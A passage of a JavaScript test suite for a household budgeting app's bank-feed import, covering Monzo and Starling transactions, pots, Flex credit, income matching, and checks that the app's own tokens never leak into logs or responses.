  const readE = (G, txns) => G.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns: txns.map(t => Object.assign({acc: "acc_00009main", pending: false, declined: false, card: false, pot: "", load: false, category: "transfers"}, t))}, "2026-10-01", []);
  const readS = (G, txns) => G.c.bankApply_("sophie", {provider: "starling", accounts: [], txns: txns.map(t => Object.assign({acc: "sacc-0001", pending: false, declined: false, reversed: false, card: false, pot: "", load: false, category: "general"}, t))}, "2026-10-01", []);
  const eIn = {id: "tx_combo", date: "2026-12-28", amount: -340, name: "SOPHIE EXAMPLE"}, sOut = {id: "sfi-combo", date: "2026-12-28", amount: 340, name: "Ethan Example"};
  const check = (G, label) => {
    G.c.CACHE_ = {}; const d = B.load(G.c.allTables_(), "2026-12-29"), live = grow(G, "settlements").filter(r => !r.deleted);
    const loan = B.loans(d, "ethan", "2026-12-29")[0], share = B.occurrences(d, d.byId["s-to-e-bills"], "2026-12-20", "2027-01-05").find(o => o.orig === "2027-01-01");
    ok("IOU+SHARE " + label + ": one settlement, the £200 repayment, from both feeds", live.length === 1 && Math.abs(live[0].amount - 200) < 0.001 && live[0].loan === "sofa" && live[0].key === "loan:sofa:2026-12-28" && String(live[0].bankId).split(",").sort().join(",") === "ethan:tx_combo,sophie:sfi-combo", live);
    ok("IOU+SHARE " + label + ": the IOU has £400 left, and January's bills share is paid", Math.abs(loan.paid - 200) < 0.001 && Math.abs(loan.left - 400) < 0.001 && share && share.paid, {loan: [loan.paid, loan.left], share});
    ok("IOU+SHARE " + label + ": and none of it is spending", !grow(G, "transactions").some(r => /combo/.test(String(r.bankId)) && !r.deleted));
  };
  let G = bankEnv(); readE(G, [eIn]); readS(G, [sOut]); check(G, "his side first");
  const before = JSON.stringify(grow(G, "settlements").map(r => [r.id, r.amount, r.bankId, r.deleted]));
  readE(G, [eIn]); readS(G, [sOut]);
  ok("IOU+SHARE: reading both again changes no settlement", JSON.stringify(grow(G, "settlements").map(r => [r.id, r.amount, r.bankId, r.deleted])) === before);
  check(G, "read again");
  G = bankEnv(); readS(G, [sOut]); readE(G, [eIn]); check(G, "her side first");
  NOW = was;
}

// ================= no secrets anywhere they shouldn't be =================
const secrets = Object.values(SECRET).concat(["acc-ETHAN-3-eeeeeeee", "ref-ETHAN-3-ffffffff", "acc-ETHAN-4-gggggggg"]);
const sheetText = JSON.stringify(Object.values(F.env.sheets).map(s => s._s.cells));
const statusText = Object.keys(F.env.props).filter(k => /^BANK_STATUS_/.test(k)).map(k => F.env.props[k]).join("\n");
const leaks = (label, text) => secrets.filter(x => String(text).indexOf(x) >= 0).map(x => label + ": " + x.slice(0, 12));
const found = [].concat(leaks("responses", responses.join("\n")), leaks("logs", F.env.logs.join("\n")), leaks("sheet", sheetText), leaks("status", statusText));
ok("no token, refresh token, client secret or code in any response, log, the sheet or the status", found.length === 0, found);
ok("no secret anywhere in Script Properties (editors can see those)", Object.keys(F.env.props).every(k => !secrets.some(x => F.env.props[k].indexOf(x) >= 0)));
ok("secrets only under BANK_TOKEN_ / BANK_CLIENT_ / BANK_OAUTH_ in the owner's User Properties", Object.keys(F.env.userProps).every(k => /^BANK_(TOKEN|TOKEN_NEXT|CLIENT|OAUTH)_/.test(k)));
{
  // Y1: money in that nothing planned (selling something) is kept as a payment of less than nothing, for no budget, so it
  // shows in Recent and in its account: once, however often it's read, and not if it's one the plan already has
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat([
    mtx("tx_y1_sale", "2026-11-16", 4000, {counterparty: {name: "A BUYER"}, category: "general", time: "10:00:00"}),
    mtx("tx_y1_rent", "2026-11-13", 50000, {counterparty: {name: "RENT SHARE"}, category: "transfers", time: "10:00:00"})
  ]);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const inRows = () => grow(G, "transactions").filter(r => /tx_y1_/.test(r.id));
  ok("Y1: unplanned money in is kept for review before treating it as spare", inRows().length === 1 && inRows()[0].id === "bk-monzo-tx_y1_sale" && +inRows()[0].amount === -40 && !inRows()[0].budget && inRows()[0].account === "e-main" && inRows()[0].note === "A BUYER" && String(inRows()[0].review) === "true", inRows());
  ok("Y1: a regular payment to you (Sophie's rent share) is not, as the plan has it", !inRows().some(r => /rent/.test(r.id)), inRows());
  NOW += 30 * 60000; G.c.bankPoll(); G.c.bankPoll();
  ok("Y1: reading again doesn't add it twice", inRows().length === 1, inRows());
  const dB = B.load(G.c.allTables_(), "2026-11-17"), cashIn = B.balances(dB, "2026-11-17");
  ok("Y1: the engine counts it as money in to the account, and as no spending", B.flows(dB, "2026-11-15", "2026-11-17").some(f => f.account === "e-main" && f.amount === 40) && B.todo(dB, "ethan", "2026-11-17").every(x => !/A BUYER/.test(x.what + x.why)), B.flows(dB, "2026-11-15", "2026-11-17"));
  // dismissed on a phone: it stays dismissed
  G.call({key: G.kE, ops: [{op: "delete", table: "transactions", id: "bk-monzo-tx_y1_sale"}]});
  NOW += 30 * 60000; G.c.bankPoll();
  ok("Y1: one dismissed on the phone stays dismissed", grow(G, "transactions").find(r => r.id === "bk-monzo-tx_y1_sale").deleted === true);
}
{
  // PC: a pot with virtual cards (the Bills pot) pays by card from its own ledger account, so those payments are only in
  // the pot's own feed (seen in Ethan's real feed: a Klarna payment on the Bills pot's card, nothing in the account's).
  // Budgie finds the ledger from the pot's moves in the account's feed, reads the pot's feed too, and takes only its card
  // payments: a planned bill paid by the pot's card is the bill, anything else is a payment from the pot. The pot's own
  // copy of a move isn't a second move, and the ledger is remembered for a read with no move in it.
  freshMonzo(); NOW = RealDate.parse("2026-11-07T20:00:00Z");
  const pots0 = monzo.pots; monzo.pots = pots0.map(x => x.id === "pot_bills" ? Object.assign({}, x, {has_virtual_cards: true, available_for_bills: true}) : x);
  monzo.ledgers = {acc_00009potbills: true};
  const led = {account_id: "acc_00009potbills"};
  monzo.txns = monzoData(planned).concat(
    billsWd("tx_pc_wd", "2026-11-02", 1900, "monzo-paid", "06:00:00"), monzoPaid("tx_pc_max", "2026-11-02", 1900, "Max", "06:00:00"),
    mtx("tx_pc_mirror", "2026-11-02", 1900, Object.assign({scheme: "uk_retail_pot", category: "transfers", description: "pot_bills", time: "06:00:00", metadata: {pot_withdrawal_id: "potwd_tx_pc_wd"}}, led)),
    mtx("tx_pc_klarna", "2026-11-06", -4666, Object.assign({scheme: "mastercard", category: "general", merchant: merchant("vonhaus.com", "general"), description: "KLARNA*VONHAUS.COM", time: "23:33:11", metadata: {eligible_for_pot_cover: "true"}}, led)),
    mtx("tx_pc_voxi", "2026-11-05", -1500, Object.assign({scheme: "mastercard", category: "bills", merchant: merchant("VOXI", "bills"), description: "VOXI", time: "08:00:00"}, led)));
  const G = bankEnv(t => { t.meta.push({key: "pot.pairFromAt", value: "1"}); t.bills.push({id: "e-voxi", person: "ethan", name: "VOXI phone", amount: 15, account: "e-bills", unit: "month", on: "5", start: "2026-10-05"}); });
  connectMonzo(G, {acc_00009main: "e-main", pot_bills: "e-bills", pot_food: "e-food"});
  const tx = () => grow(G, "transactions"), live = (r) => !!r && r.deleted !== true;
  const kl = tx().find(r => r.id === "bk-monzo-tx_pc_klarna");
  ok("PC: a payment on the Bills pot's card comes in, from the Bills pot", live(kl) && kl.account === "e-bills" && kl.amount === 46.66, kl);
  ok("PC: a planned bill paid by the pot's card is the bill (no payment row)", !live(tx().find(r => r.id === "bk-monzo-tx_pc_voxi")), tx().find(r => r.id === "bk-monzo-tx_pc_voxi"));
  ok("PC: the pot's own copy of a move isn't brought in", !grow(G, "moves").some(m => /tx_pc_mirror/.test(m.id) && m.deleted !== true) && !live(tx().find(r => /tx_pc_mirror/.test(r.id))));
  const st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  ok("PC: the pot's ledger is remembered", st.potLedgers && st.potLedgers.pot_bills === "acc_00009potbills", st.potLedgers);
  // a later card payment, with no pot move in the account's feed in the last 35 days: still found
  NOW = RealDate.parse("2026-12-20T20:00:00Z");
  monzo.txns.push(mtx("tx_pc_later", "2026-12-20", -999, Object.assign({scheme: "mastercard", category: "general", merchant: merchant("Garden Centre", "shopping"), time: "18:00:00"}, led)));
  G.c.bankPoll();
  const later = tx().find(r => r.id === "bk-monzo-tx_pc_later");
  ok("PC: a later pot card payment is found from the remembered ledger", live(later) && later.account === "e-bills" && later.amount === 9.99, later);
  // a pot feed Monzo won't share: skipped, and the rest of the read still counts
  delete monzo.ledgers.acc_00009potbills;
  NOW += 20 * 60000; monzo.txns.push(mtx("tx_pc_main2", "2026-12-20", -500, {merchant: merchant("Corner Shop", "groceries"), category: "groceries", time: "19:30:00"}));
  G.c.bankPoll();
  const st2 = JSON.parse(G.env.props.BANK_STATUS_ethan);
  ok("PC: a pot feed that can't be read doesn't stop the read", live(tx().find(r => r.id === "bk-monzo-tx_pc_main2")) && !st2.needsReconnect && Array.isArray(st2.potErrors), st2);
  // a hold on the pot's card (a hotel, say), and then a read more than a week later when the pot's feed can't be read: the
  // hold wasn't looked for, so it isn't taken off as dropped (that took a real payment off until the feed came back)
  monzo.ledgers.acc_00009potbills = true; NOW += 20 * 60000;
  monzo.txns.push(mtx("tx_pc_hold", "2026-12-20", -12000, Object.assign({scheme: "mastercard", category: "holidays", merchant: merchant("Seaside Hotel", "holidays"), time: "19:40:00", pending: true}, led)));
  G.c.bankPoll();
  ok("PC: a hold on the pot's card comes in", live(tx().find(r => r.id === "bk-monzo-tx_pc_hold")) && JSON.parse(G.env.props.BANK_STATUS_ethan).pending.tx_pc_hold);
  delete monzo.ledgers.acc_00009potbills; NOW = RealDate.parse("2026-12-29T20:00:00Z");
  G.c.bankPoll();
  ok("PC: a pot feed that can't be read doesn't take its hold off as dropped", live(tx().find(r => r.id === "bk-monzo-tx_pc_hold")) && JSON.parse(G.env.props.BANK_STATUS_ethan).pending.tx_pc_hold, tx().find(r => r.id === "bk-monzo-tx_pc_hold"));
  // read again, the hold really gone from the pot's feed: then it is
  monzo.ledgers.acc_00009potbills = true; monzo.txns = monzo.txns.filter(t => t.id !== "tx_pc_hold"); NOW += 20 * 60000;
  G.c.bankPoll();
  ok("PC: once the pot's feed is read and the hold isn't there, it's taken off", !live(tx().find(r => r.id === "bk-monzo-tx_pc_hold")));
  monzo.pots = pots0; monzo.ledgers = {};
}
{
  // Y2: money in from Moneybox is a move from the Cash ISA, not money in; and money in that's already a move in Budgie
  // (one you logged) isn't added again. A money-in row an older read kept for one is taken off.
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat([
    mtx("tx_y2_box", "2026-11-16", 40000, {counterparty: {name: "Moneybox"}, description: "MONEYBOX", category: "transfers", time: "09:00:00"}),
    mtx("tx_y2_box2", "2026-11-12", 5000, {counterparty: {name: "Moneybox"}, description: "MONEYBOX", category: "transfers", time: "09:00:00"}),
    mtx("tx_y2_sale", "2026-11-15", 2500, {counterparty: {name: "A BUYER"}, category: "general", time: "10:00:00"})
  ]);
  const G = bankEnv(t => {
    t.moves.push({id: "mv-y2-logged", date: "2026-11-16", person: "ethan", from: "e-isa", to: "e-main", amount: 400, key: "isa-out", note: "From the ISA"});
    // what an older read kept for the £50 one
    t.transactions.push({id: "bk-monzo-tx_y2_box2", date: "2026-11-12", person: "ethan", amount: -50, budget: "", account: "e-main", note: "Moneybox", source: "monzo", bankId: "tx_y2_box2", review: false});
  });
  connectMonzo(G, {acc_00009main: "e-main"});
  const live = r => !!r && r.deleted !== true, tx = id => grow(G, "transactions").find(r => r.id === id), mv = id => grow(G, "moves").find(r => r.id === id);
  ok("Y2: Moneybox money in already logged as a move isn't money in or a second move", !live(tx("bk-monzo-tx_y2_box")) && !live(mv("bk-monzo-tx_y2_box")), [tx("bk-monzo-tx_y2_box"), mv("bk-monzo-tx_y2_box")]);
  const m2 = mv("bk-monzo-tx_y2_box2");
  ok("Y2: Moneybox money in not logged becomes a move from the Cash ISA, and the older money-in row is taken off", live(m2) && m2.from === "e-isa" && m2.to === "e-main" && +m2.amount === 50 && !live(tx("bk-monzo-tx_y2_box2")), [m2, tx("bk-monzo-tx_y2_box2")]);
  ok("Y2: other money in is still kept", live(tx("bk-monzo-tx_y2_sale")) && +tx("bk-monzo-tx_y2_sale").amount === -25);
  NOW += 30 * 60000; G.c.bankPoll();
  ok("Y2: and stays that way on the next read", !live(tx("bk-monzo-tx_y2_box")) && grow(G, "moves").filter(r => /tx_y2_box2/.test(r.id) && r.deleted !== true).length === 1);
}
// an error from the bank is shown without anything secret in it
ok("errors are scrubbed", c.bankScrub_("sophie", "failed Bearer " + SECRET.starling + " token=" + SECRET.starling).indexOf(SECRET.starling) < 0);

// ================= triggers =================
c.installBankTrigger(); c.installBankTrigger(); c.installTriggers();
const trig = F.env.triggers.map(t => t.getHandlerFunction()).sort();
ok("bank poll every 15 minutes, kept by installTriggers", trig.filter(n => n === "bankPoll").length === 1 && trig.indexOf("refreshBudgetTabs") >= 0, trig);
ok("sync without an action is unchanged", call({key: kE}).ok === true && Array.isArray(call({key: kE}).rows.transactions));

// Receipt lookup is private, read-only and explains exactly where a charge was reconciled.
{
 const R=bankEnv(t=>{t.exceptions.push({id:'match-example',item:'e-phone',date:'2026-11-05',action:'paid',bankId:'receipt-max'});t.settings.push({person:'ethan',key:'bank.map.acc-example',value:'e-bills'});t.transactions.push({id:'removed-max',person:'ethan',date:'2026-11-05',amount:19,account:'e-main',note:'Max',bankId:'receipt-max',deleted:true,by:'ethan'});});
 R.c.bankSet_(R.c.bankKey_('TOKEN','ethan'),{provider:'monzo',access:SECRET.access1});
 R.c.bankSet_(R.c.bankKey_('STATUS','ethan'),{accounts:[{extId:'acc-example',name:'Bills',kind:'pot'}]});
 R.c.monzoRead_=()=>({txns:[{id:'receipt-max',name:'Max',date:'2026-11-05',amount:19,acc:'acc-example',pending:false}],potErrors:[]});
 let before=JSON.stringify(R.c.allTables_()),r=R.call({key:R.kE,action:'bank.receipts',query:'max'});
 ok('receipt lookup returns the bank fact and reconciliation',r.ok&&r.receipts.length===1&&r.receipts[0].amount===19&&r.receipts[0].account==='Bills & Rent pot'&&r.receipts[0].matched[0]==='Phone',r);
 ok('receipt lookup never changes the ledger',JSON.stringify(R.c.allTables_())===before);
 ok('receipt lookup identifies a removed receipt',r.receipts[0].removed===true&&!r.receipts[0].recorded);
 const restored=R.call({key:R.kE,ops:[{op:'put',table:'transactions',row:{id:'removed-max',deleted:false,review:true}}]});
 ok('removed bank receipt can be explicitly recovered without rewriting bank facts',restored.applied.length===1&&rows(R,'transactions').find(x=>x.id==='removed-max').bankId==='receipt-max'&&rows(R,'transactions').find(x=>x.id==='removed-max').account==='e-main');
 const checked=R.call({key:R.kE,action:'bank.receipts',query:'max'});ok('restored receipt is visible to reconciliation lookup',checked.receipts[0].recorded&&!checked.receipts[0].removed);
 ok('receipt lookup cannot read the partner bank',R.call({key:R.kS,action:'bank.receipts',query:'max'}).ok===false);
 ok('receipt lookup requires a bounded search',R.call({key:R.kE,action:'bank.receipts',query:'m'}).ok===false&&R.call({key:R.kE,action:'bank.receipts',query:'x'.repeat(61)}).ok===false);
 ok('receipt lookup exposes no tokens or external bank IDs',!JSON.stringify(r).includes(SECRET.access1)&&!JSON.stringify(r).includes('acc-example')&&!JSON.stringify(r).includes('receipt-max'));
}

// Net payday instructions keep one actual movement and non-cash allocation evidence.
{
 NOW=RealDate.parse('2026-10-29T20:00:00Z');
 const make=(extra)=>bankEnv(t=>{
  for(const k of ['bills','budgets','transfers','transactions','moves','loans','loanItems','settlements','goals','valuations','amounts','exceptions','settings','income'])t[k]=[];
  t.income=[{id:'pay',person:'ethan',amount:2000,isPay:true,account:'e-main',unit:'month',on:'last thursday',start:'2026-10-29'}];
  t.budgets=[{id:'fun',person:'ethan',name:'Fun',amount:200,mode:'daily',account:'e-food'}];
  t.settings=[{person:'ethan',key:'start',value:'2026-10-29'},{person:'ethan',key:'payday.netFrom',value:'2026-10-29'},{person:'ethan',key:'bank.map.acc_main',value:'e-main'},{person:'ethan',key:'bank.map.pot_food',value:'e-food'}];
  t.valuations=[{id:'open',account:'e-main',date:'2026-10-28',amount:0},{id:'food-open',account:'e-food',date:'2026-10-28',amount:0}];
  t.transactions=[{id:'monitor',person:'ethan',date:'2026-10-29',amount:80,budget:'fun',account:'e-main'}];if(extra)extra(t);
 });
 const read=(ids=['net-fund'])=>({provider:'monzo',accounts:[],txns:ids.map(id=>({id,acc:'acc_main',pot:'pot_food',date:'2026-10-29',amount:id==='net-return'?-120:120,name:'',category:'savings'}))});
 const left=G=>{G.c.CACHE_={};return B.paydaySteps(B.load(G.c.allTables_(),'2026-10-29'),'ethan','2026-10-29').steps[0].remaining;};
 const G=make();G.c.bankApply_('ethan',read(),'2026-10-01',[]);let mv=rows(G,'moves');ok('NET: imported 120 carries allocation evidence',mv.length===1&&mv[0].amount===120&&/^net:/.test(mv[0].key),mv);near('NET: original 200 allocation completed by 120 real cash',left(G),0);
 G.c.bankApply_('ethan',read(),'2026-10-01',[]);ok('NET: repeated bank reads remain one movement',rows(G,'moves').length===1);
 G.c.bankApply_('ethan',read(['net-fund','net-return']),'2026-10-01',[]);near('NET: actual returned transfer reopens',left(G),120);
 G.c.bankApply_('ethan',read(['net-fund','net-return','net-redo']),'2026-10-01',[]);near('NET: actual re-funding completes',left(G),0);ok('NET: all three actual bank movements preserved',rows(G,'moves').length===3);
 const L=make(t=>t.moves.push({id:'bk-monzo-net-fund',person:'ethan',date:'2026-10-29',amount:120,from:'e-main',to:'e-food',key:'bank:net-fund',by:'bank'}));L.c.bankApply_('ethan',read(),'2026-10-01',[]);ok('NET: an earlier loose move is reconciled without a new cash entry',rows(L,'moves').length===1&&/^net:/.test(rows(L,'moves')[0].key));near('NET: reclassified old loose move completes allocation',left(L),0);
 const P=make(t=>{let s=B.paydaySteps(B.load(t,'2026-10-29'),'ethan','2026-10-29').steps[0],key=B.partialNetKey(s,60);t.moves.push({id:'half1',person:'ethan',date:'2026-10-29',amount:60,from:'e-main',to:'e-food',key});s=B.paydaySteps(B.load(t,'2026-10-29'),'ethan','2026-10-29').steps[0];t.moves.push({id:'half2',person:'ethan',date:'2026-10-29',amount:60,from:'e-main',to:'e-food',key:s.key});});
 const halves=read(['first60','second60']);halves.txns.forEach(t=>t.amount=60);P.c.bankApply_('ethan',halves,'2026-10-01',[]);ok('NET: each of two manual partials matches one bank receipt',rows(P,'moves').filter(x=>!x.deleted).length===2,rows(P,'moves'));
 const privacy=make(t=>t.settings.push({id:'ethan:scenario.car',person:'ethan',key:'scenario.car',value:'private scenario'},{id:'ethan:reconcile.2026-10-29',person:'ethan',key:'reconcile.2026-10-29',value:'private review'}));
 ok('NET: scenarios and reconciliation notes remain private',!JSON.stringify(privacy.call({key:privacy.kS,full:true}).rows.settings).includes('private '));
 const Legacy=make(),legacyData=read(['gross-funding','gross-return']);legacyData.txns[0].amount=200;legacyData.txns[1].amount=-80;Legacy.c.bankApply_('ethan',legacyData,'2026-10-01',[]);near('NET: old gross funding is still recognised',left(Legacy),0);Legacy.c.CACHE_={};ok('NET: separate real reimbursement is not requested again',!B.todo(B.load(Legacy.c.allTables_(),'2026-10-29'),'ethan','2026-10-29').some(x=>/^back:fun:/.test(x.key)));
 const Gap=make(t=>{t.settings.find(x=>x.key==='start').value='2026-10-26';t.valuations.find(x=>x.account==='e-food').amount=100;t.valuations.push({id:'gap-before',account:'e-food',date:'2026-10-29',amount:60,updated:1});t.transactions[0].amount=150;});
 Gap.c.bankApply_('ethan',{provider:'monzo',accounts:[{extId:'pot_food',kind:'pot',balance:50}],txns:[{id:'gap-net',acc:'acc_main',pot:'pot_food',date:'2026-10-29',amount:-10,name:'',category:'savings'}]},'2026-10-01',[]);let gapMove=rows(Gap,'moves')[0];ok('NET: budget catch-up and reimbursement share one actual bank move',gapMove&&gapMove.amount===10&&/^net:/.test(gapMove.key));Gap.c.CACHE_={};near('NET: budget cash gap stays funded after bank import',B.paydaySteps(B.load(Gap.c.allTables_(),'2026-10-29'),'ethan','2026-10-29').steps.find(x=>x.account==='e-food').fill,0);
}
// Scheduled non-salary income is a confirmed occurrence, never a silently
// discarded incoming receipt. All amounts and names in this fixture are invented.
{
 NOW=RealDate.parse('2026-10-30T20:00:00Z');
 const make=extra=>bankEnv(t=>{
  for(const k of ['income','bills','budgets','transfers','transactions','moves','loans','loanItems','settlements','goals','valuations','amounts','exceptions','settings'])t[k]=[];
  t.income=[{id:'support',person:'sophie',name:'Family support example',amount:240,account:'s-main',unit:'month',on:'last working day',start:'2026-10-01'},
   {id:'salary',person:'sophie',name:'NHS example',amount:1800,isPay:true,account:'s-main',unit:'month',on:'27',start:'2026-11-01'}];
  t.settings=[{person:'sophie',key:'start',value:'2026-10-25'},{person:'sophie',key:'bank.map.example-main',value:'s-main'},{person:'sophie',key:'bank.map.example-pot',value:'s-rent'}];
  if(extra)extra(t);
 });
 const tx=(id='support-receipt',extra={})=>Object.assign({id,acc:'example-main',date:'2026-10-30',amount:-240,name:'Example sender'},extra);
 const read=(G,txns)=>G.c.bankApply_('sophie',{provider:'starling',accounts:[],txns},'2026-10-01',[]);
 const marks=G=>rows(G,'exceptions').filter(x=>x.item==='support'&&x.action==='paid'&&!x.deleted);
 const G=make();read(G,[tx()]);
 ok('INC: non-salary income gets bank-paid evidence',marks(G).length===1&&marks(G)[0].bankId==='support-receipt');
 ok('INC: matched income is not also a transaction',rows(G,'transactions').length===0);
 G.c.CACHE_={};let d=B.load(G.c.allTables_(),'2026-10-30');
 ok('INC: confirmed income remains outside salary periods',B.periodAt(d,'sophie','2026-10-30').opening&&B.occurrencesAll(d,d.byId.support,'2026-10-30','2026-10-31')[0].via==='bank');
 read(G,[tx()]);ok('INC: repeated read is idempotent',marks(G).length===1&&rows(G,'transactions').length===0);
 read(G,[tx(),tx('extra-receipt',{date:'2026-10-31'})]);ok('INC: one occurrence cannot swallow a second receipt',rows(G,'transactions').filter(x=>!x.deleted&&x.bankId==='extra-receipt').length===1&&marks(G).length===1);
 read(G,[tx('support-receipt',{reversed:true}),tx('extra-receipt',{date:'2026-10-31'})]);ok('INC: reversal removes original evidence',marks(G).length===0);
 const A=make(t=>t.income.push({...t.income[0],id:'second-support',name:'Other support example'}));read(A,[tx()]);ok('INC: two equally plausible rules stay unresolved',!marks(A).length&&rows(A,'transactions').filter(x=>!x.deleted).length===1);
 const C=make();read(C,[tx('one'),tx('two')]);ok('INC: two equally plausible receipts are both retained',!marks(C).length&&rows(C,'transactions').filter(x=>!x.deleted).length===2);
 const E=make();read(E,[tx('early',{date:'2026-10-29'})]);ok('INC: early receipt records actual day without changing salary rule',marks(E).length===1&&rows(E,'exceptions').some(x=>x.item==='support'&&x.action==='move'&&x.newDate==='2026-10-29')&&!rows(E,'exceptions').some(x=>x.item==='salary'));
 const L=make();read(L,[tx('late',{date:'2026-10-31'})]);ok('INC: late receipt records actual day',marks(L).length===1&&rows(L,'exceptions').some(x=>x.item==='support'&&x.action==='move'&&x.newDate==='2026-10-31'));
 const M=make(t=>t.moves.push({id:'known-move',person:'sophie',date:'2026-10-30',from:'s-savings',to:'s-main',amount:240}));read(M,[tx()]);ok('INC: known own-account withdrawal is not family support',marks(M).length===0);
 const P=make();read(P,[tx(),tx('pot-withdrawal',{pot:'example-pot',amount:-240})]);ok('INC: raw Space withdrawal is not income evidence',marks(P).length===0);
 for(const [label,extra] of [['load',{load:true}],['card refund',{card:true}],['declined',{declined:true}],['reversed',{reversed:true}],['Moneybox',{name:'Moneybox withdrawal'}],['wrong amount',{amount:-250}],['outside window',{date:'2026-10-24'}]]){
  const X=make();read(X,[tx('excluded',extra)]);ok('INC: excludes '+label,marks(X).length===0);
 }
 const S=make(t=>t.income.push({id:'other-owner',person:'ethan',name:'Private support',amount:241,account:'e-main',unit:'once',start:'2026-10-30'}));read(S,[tx('other',{amount:-241})]);ok('INC: cannot mark another person income paid',!rows(S,'exceptions').some(x=>x.item==='other-owner'));
}

// ================= Monzo Flex (1.7.3) =================
// The shapes are the ones seen in a real Flex feed; every name and amount here is made up.
const FLEX = "acc_00009flex";
const flexAcc = {id: FLEX, description: "monzoflex_0000EXAMPLE", type: "uk_monzo_flex", closed: false, created: "2025-01-01T00:00:00Z"};
// a card payment on Flex (money owed), or its refund (no monzo_flex_id)
const fcard = (id, date, minor, name, cat, extra) => mtx(id, date, minor, Object.assign({account_id: FLEX, scheme: "mastercard", merchant: merchant(name, cat), category: cat, metadata: Object.assign({is_flex_direct_virtual_card_tx: "true"}, minor < 0 ? {monzo_flex_id: "flex_" + id} : {})}, extra || {}));
// a repayment: on Flex it's money in, Monzo's own scheme; on the current account, money out of the same amount
const frepay = (id, date, minor, extra) => mtx(id, date, minor, Object.assign({account_id: FLEX, scheme: "monzo_flex", category: "transfers", description: "Flex", metadata: {flex_transaction_type: "repayment", monzo_flex_id: "flex_plan_" + id}}, extra || {}));
const mainFlex = (id, date, minor, extra) => mtx(id, date, minor, Object.assign({description: "Flex", category: "transfers"}, extra || {}));
const flexEnv = (more) => bankEnv(t => {
  t.accounts.push({id: "e-flex", owner: "ethan", name: "Monzo Flex credit", kind: "credit", purpose: "Monzo Flex purchases and outstanding credit", order: 7});
  // a repayment the current account's feed brought in before Budgie read Flex: a payment called "Flex", not checked yet
  t.transactions.push({id: "bk-monzo-m_rep1", date: "2026-10-29", person: "ethan", amount: 300, budget: "", account: "e-main", note: "Flex", source: "monzo", bankId: "m_rep1", review: true, by: "bank"});
  if (more) more(t);
});
const live = (G, t) => grow(G, t).filter(r => !r.deleted && r.deleted !== "TRUE");
const flexReqs = () => reqs.filter(r => /\/transactions\?/.test(r.url) && new URL(r.url).searchParams.get("account_id") === FLEX);
{
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const keepAcc = monzo.accounts;
  monzo.accounts = keepAcc.concat([flexAcc]);
  monzo.flexBalance = {id: FLEX, body: {balance: -20537, total_balance: -20537, currency: "GBP", spend_today: 0}};
  const flexFeed = [
    fcard("f_old", "2026-10-20", -2500, "Corner Shop", "groceries"),
    fcard("f_lidl", "2026-11-04", -3990, "Lidl", "groceries"),
    fcard("f_ikea", "2026-11-06", -12000, "IKEA", "shopping"),
    fcard("f_ebay", "2026-11-07", -1948, "eBay", "shopping"),
    fcard("f_ebayref", "2026-11-08", 1948, "eBay", "shopping"),
    fcard("f_chk", "2026-11-10", -100, "Phone Network", "general", {time: "09:00:00"}),
    fcard("f_chkrel", "2026-11-10", 100, "Phone Network", "general", {time: "09:05:00"}),
    fcard("f_dec", "2026-11-11", -999, "Cinema", "entertainment", {decline_reason: "INSUFFICIENT_FUNDS"}),
    fcard("f_rest", "2026-11-15", -4500, "Pizza Place", "eating_out", {pending: true}),
    frepay("f_rep1", "2026-10-29", 30000, {time: "14:00:00"})
  ];
  monzo.txns = monzoData(planned).concat(flexFeed, [mainFlex("m_rep1", "2026-10-29", -30000, {time: "14:00:00"})]);
  const G = flexEnv();
  // Peckish posts the Lidl shop it planned, against the Food pot (it doesn't know the card was Flex)
  const pk = G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "peckish-lidl", date: "2026-11-04", person: "ethan", amount: 38.5, budget: "e-food-b", account: "e-food", note: "Lidl shop (Peckish)", source: "peckish"}}]});
  ok("FLEX: Peckish's shop is in", pk.ok && pk.applied.length === 1, {applied: pk.applied, rejected: pk.rejected});
  reqs.length = 0;
  connectMonzo(G, {pot_bills: "e-bills", pot_food: "e-food"});
  // ----- before it's mapped -----
  const st1 = G.call({key: G.kE, action: "bank.status"}).bank, fx = st1.accounts.find(a => a.extId === FLEX);
  ok("FLEX map: Flex is listed to map, as credit, by a readable name, with what's owed", !!fx && fx.kind === "credit" && fx.name === "Monzo Flex" && Math.abs(fx.balance + 205.37) < 0.001 && fx.mappedTo === null, st1.accounts);
  ok("FLEX map: an unmapped Flex is never the main account (nothing of it is a payment yet)", !grow(G, "transactions").some(r => /^f_/.test(String(r.bankId))) && !grow(G, "moves").some(r => r.to === "e-flex" || /f_rep/.test(r.id)), grow(G, "transactions").filter(r => /^f_/.test(String(r.bankId))));
  ok("FLEX map: and the repayment already brought in stays as it was until then", (grow(G, "transactions").find(r => r.id === "bk-monzo-m_rep1") || {}).deleted !== true);
  ok("FLEX history: Flex is never read from before you started (a day early, for the time zone)", flexReqs().length > 0 && flexReqs().every(r => { const s = new URL(r.url).searchParams.get("since"); return s && (/^tx_/.test(s) || s >= "2026-10-25T00:00:00"); }), flexReqs().map(r => r.url));
  ok("FLEX map: Flex can't be mapped to a pot", G.call({key: G.kE, action: "bank.map", extId: FLEX, account: "e-food"}).ok === false);
  ok("FLEX map: nor a pot to the credit account", G.call({key: G.kE, action: "bank.map", extId: "pot_food", account: "e-flex"}).ok === false);
  ok("FLEX map: Flex maps to the credit account", G.call({key: G.kE, action: "bank.map", extId: FLEX, account: "e-flex"}).ok === true);
  reqs.length = 0; NOW += 60000;
  const sy = G.call({key: G.kE, action: "bank.syncNow"});
  ok("FLEX: the read after mapping works", sy.ok, sy);
  ok("FLEX history: the read after mapping goes back to the day you started, not the 89 days", flexReqs().length > 0 && new URL(flexReqs()[0].url).searchParams.get("since") === "2026-10-25T00:00:00.000Z", flexReqs().map(r => r.url));
  const tx = id => grow(G, "transactions").find(r => String(r.bankId) === id && !r.deleted && r.deleted !== "TRUE");
  ok("FLEX history: a Flex payment from before you started isn't brought in", !grow(G, "transactions").some(r => r.bankId === "f_old"));
  const ikea = tx("f_ikea");
  ok("FLEX purchase: a card payment on Flex is spending on the credit account, to check, with its budget guessed", !!ikea && ikea.account === "e-flex" && Math.abs(ikea.amount - 120) < 0.001 && ikea.budget === "e-fun" && (ikea.review === true || ikea.review === "TRUE"), ikea);
